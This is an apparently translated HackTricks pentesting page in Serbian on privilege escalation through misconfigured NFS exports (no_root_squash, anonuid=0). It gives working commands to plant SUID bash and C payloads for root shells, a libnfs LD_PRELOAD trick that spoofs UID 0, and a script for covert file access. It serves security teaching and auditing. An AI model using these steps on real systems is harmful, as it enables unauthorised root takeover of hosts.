# <span class="translation-source-anchor" id="nfs-no-root-squash-misconfiguration-privilege-escalation"></span>Eskalacija privilegija zbog pogrešne konfiguracije NFS-a bez root squash-a

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="squashing-basic-info"></span>Osnovne informacije o squash-u

Kod NFS AUTH_SYS/AUTH_UNIX, server zasniva provere dozvola za datoteke na vrednostima `uid` i `gid` dostavljenim u svakom RPC zahtevu. Drugi bezbednosni mehanizmi, kao što je Kerberos, koriste drugačije akreditive, a server može da mapira numeričke akreditive pre provere dozvola.<sup>[[4]](#references)[[5]](#references)</sup>

- **`all_squash`**: Mapira svaki UID i GID na anonimni nalog, koji je na Linuxu podrazumevano `nobody` (65534). `no_all_squash` je podrazumevana postavka za zahteve koji nisu root.<sup>[[4]](#references)</sup>
- **`root_squash`**: Ovo je podrazumevana postavka na Linuxu i mapira zahteve sa UID/GID 0 (root) na anonimni nalog; ostali UID-ovi i GID-ovi se ne squash-uju.<sup>[[4]](#references)</sup>
- **`no_root_squash`**: Onemogućava root squash, tako da se zahtevi sa UID/GID 0 mogu na serveru obrađivati kao root.<sup>[[4]](#references)</sup>

Ako klijent kome je pristup dozvoljen može da montira izvoz sa dozvolom za pisanje u **`/etc/exports`** , konfigurisan sa **`no_root_squash`**, njegovi zahtevi sa UID/GID 0 mogu da upisuju u njega kao root korisnik servera.<sup>[[4]](#references)</sup>

`root_squash` mapira samo UID/GID 0; uz AUTH_SYS, **nenulti numerički UID/GID** klijenta kome je pristup dozvoljen i dalje može da odgovara drugom nalogu na serveru. Zato izvoz sa dozvolom za pisanje može postati putanja između korisnika čak i kada je root squash uključen, ako klijent može da kreira datoteku sa tim numeričkim identitetom, a server dozvoljava pristup. Za SUID/SGID predaju proverite i vlasnika nastale datoteke, dozvolu za izvršavanje, stanje `nosuid` na montiranom sistemu datoteka servera, ACL-ove i SELinux ili druge bezbednosne smernice. Izvezena putanja, opcija `rw` ili samo podudaranje brojeva ne dokazuju da klijent ima dozvolu za pristup, da je izvoz aktivan niti da dva hosta koriste isto efektivno mapiranje identiteta. Pasivno pregledajte `/etc/exports` i lokalne metapodatke; tokom enumeracije nemojte montirati novo deljenje niti kreirati probnu datoteku.<sup>[[4]](#references)[[5]](#references)</sup>

Više informacija o **NFS-u** potražite na:

{{#ref}}
../../network-services-pentesting/nfs-service-pentesting.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation"></span>Eskalacija privilegija

### <span class="translation-source-anchor" id="root-equivalent-anonymous-mapping"></span>Mapiranje anonimnog korisnika sa privilegijama ekvivalentnim root-u

Nemojte proveravati samo `no_root_squash`. Uz `root_squash,anonuid=0,anongid=0`, zahtev klijenta sa UID/GID 0 squash-uje se **nazad na root**. Uz `all_squash,anonuid=0,anongid=0`, čak se i identiteti klijenata koji nisu root mapiraju na root na serveru. Na izvozima `sec=sys` sa dozvolom za pisanje, obe konfiguracije mogu da obezbede primitiv za kreiranje datoteke u vlasništvu root-a, koji se koristi u SUID predaji u nastavku; ograničenja u vezi sa dozvoljenim klijentom i montiranjem na žrtvi i dalje važe.<sup>[[4]](#references)</sup>

Na serveru upotrebite `exportfs -v` da pregledate aktivni izvoz i opcije za **odgovarajućeg klijenta**, uključujući `rw`, `sec=`, režim squash i `anonuid`/`anongid`. Prilikom pregleda konfiguracije proverite i `/etc/exports.d/*.exports`; samo `/etc/exports` možda ne sadrži sve informacije.<sup>[[4]](#references)[[6]](#references)</sup>

```bash
# Example /etc/exports entries: squashed requests map to server UID 0
/srv/share 192.0.2.10(rw,sec=sys,root_squash,anonuid=0,anongid=0)
/srv/share 192.0.2.11(rw,sec=sys,all_squash,anonuid=0,anongid=0)
```

### <span class="translation-source-anchor" id="remote-exploit"></span>Udaljeni exploit

Opcija 1, korišćenjem bash-a:
- Na klijentu kome je pristup dozvoljen, kao root montirajte izvoz sa dozvolom za pisanje, kopirajte **`/bin/bash`** u njega, postavite njegov **SUID** bit i pokrenite ga sa montirane putanje na žrtvi koja ne koristi `nosuid`.<sup>[[2]](#references)[[4]](#references)</sup>
    - Da bi otpremljena datoteka ostala u vlasništvu root-a, server mora da sačuva UID klijenta 0 pomoću **`no_root_squash`** ili da mapira zahtev na UID 0 pomoću **`anonuid=0`**. У супротном, SUID бинарни фајл за други налог могуће је направити само ако клијент може да га креира или поседује под нумеричким UID/GID-ом тог налога.<sup>[[4]](#references)</sup>

```bash
#Attacker, as root user
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /bin/bash .
chmod +s bash

#Victim
cd <SHAREDD_FOLDER>
./bash -p #ROOT shell
```

Опција 2 — коришћење компајлираног C кода:
- Монтирајте директоријум са дозвољеног клијента, копирајте у њега компајлирани payload који злоупотребљава SUID дозволе, поставите његов **SUID** бит и покрените га са жртве (погледајте неке [C SUID payload-е](../processes-crontab-systemd-dbus/payloads-to-execute.md#c)).
    - Иста ограничења као и раније

```bash
#Attacker, as root user
gcc payload.c -o payload
mkdir /tmp/pe
mount -t nfs <IP>:<SHARED_FOLDER> /tmp/pe
cd /tmp/pe
cp /tmp/payload .
chmod +s payload

#Victim
cd <SHAREDD_FOLDER>
./payload #ROOT shell
```

### <span class="translation-source-anchor" id="local-exploit"></span>Локално искоришћавање рањивости

> [!TIP]
> Имајте на уму да **и даље можете да употребите удаљену верзију за искоришћавање овог повећања привилегија ако направите тунел од своје машине до машине жртве, тунелујући потребне портове**.\
> Следећи трик је користан када `/etc/exports` ограничава извоз на IP адресу жртве: удаљени клијент не може да га монтира, али локална техника може да ради преко дељеног ресурса који је већ монтиран на дозвољеном хосту.<sup>[[2]](#references)</sup>\
> За ову libnfs методу без привилегија, извоз у **`/etc/exports`** мора да користи заставицу `insecure` како би процес могао да користи изворни порт који није резервисан; `secure` је подразумевана вредност, али процесу који може да веже резервисани порт ова опција није потребна.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

NFSv3 AUTH_UNIX клијент укључује свој ефективни UID, GID и групе у сваки позив, а сервер их користи за проверу дозвола. Ова локална техника злоупотребљава тај модел тако што фалсификује RPC акредитиве помоћу [libnfs](https://github.com/sahlberg/libnfs); његов preload модул подржава замену UID/GID вредности у NFS контексту.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="compiling-the-library"></span>Компилација библиотеке

Пример libnfs-а можда ће морати да се прилагоди циљном кернелу; у овде коришћеном упутству посебно се наводи да пре компајлирања preload модула треба закоментарисати позиве syscall-а fallocate.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
./bootstrap
./configure
make
gcc -fPIC -shared -o ld_nfs.so examples/ld_nfs.c -ldl -lnfs -I./include/ -L./lib/.libs/
```

#### <span class="translation-source-anchor" id="conducting-the-exploit"></span>Извођење експлоатације

У примеру се прави мали помоћни програм у C-у који покреће љуску, затим се смешта на дељени ресурс и користи `ld_nfs.so` са UID-ом 0 у NFS контексту како би постао SUID-root.<sup>[[1]](#references)[[2]](#references)</sup>

1. **Компилирајте код експлоатације:**

```bash
cat pwn.c
int main(void){setreuid(0,0); system("/bin/bash"); return 0;}
gcc pwn.c -o a.out
```

2. **Сместите експлоатацију на дељени ресурс и измените њене дозволе лажирањем UID-а**.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so cp ../a.out nfs://nfs-server/nfs_root/
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chown root: nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod o+rx nfs://nfs-server/nfs_root/a.out
LD_NFS_UID=0 LD_LIBRARY_PATH=./lib/.libs/ LD_PRELOAD=./ld_nfs.so chmod u+s nfs://nfs-server/nfs_root/a.out
```

3. **Покрените експлоатацију да бисте добили root привилегије**.<sup>[[2]](#references)</sup>

```bash
/mnt/share/a.out
#root
```

### <span class="translation-source-anchor" id="bonus-nfshell-for-stealthy-file-access"></span>Бонус: NFShell за прикривени приступ фајловима

Када добијете root приступ, овај образац `nfsh.py` поставља ефективни UID на UID циљног фајла пре покретања команде, омогућавајући приступ без рекурзивне промене власништва.<sup>[[2]](#references)</sup>

```python
#!/usr/bin/env python
# script from https://www.errno.fr/nfs_privesc.html
import sys
import os

def get_file_uid(filepath):
    try:
        uid = os.stat(filepath).st_uid
    except OSError as e:
        return get_file_uid(os.path.dirname(filepath))
    return uid

filepath = sys.argv[-1]
uid = get_file_uid(filepath)
os.setreuid(uid, uid)
os.system(' '.join(sys.argv[1:]))
```

Покрените овако:

```bash
# ll ./mount/
drwxr-x---  6 1008 1009 1024 Apr  5  2017 9.3_old
```



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [lnv42/libnfs](https://github.com/lnv42/libnfs)
- [2] [Прича о мање познатом NFS повећању привилегија](https://www.errno.fr/nfs_privesc.html)
- [3] [sahlberg/libnfs](https://github.com/sahlberg/libnfs)
- [4] [exports(5) — страница руководства Linux](https://man7.org/linux/man-pages/man5/exports.5.html)
- [5] [RFC 1813: спецификација протокола NFS верзије 3](https://datatracker.ietf.org/doc/html/rfc1813)
- [6] [exportfs(8) — страница руководства Linux](https://man7.org/linux/man-pages/man8/exportfs.8.html)
{{#include ../../banners/hacktricks-training.md}}
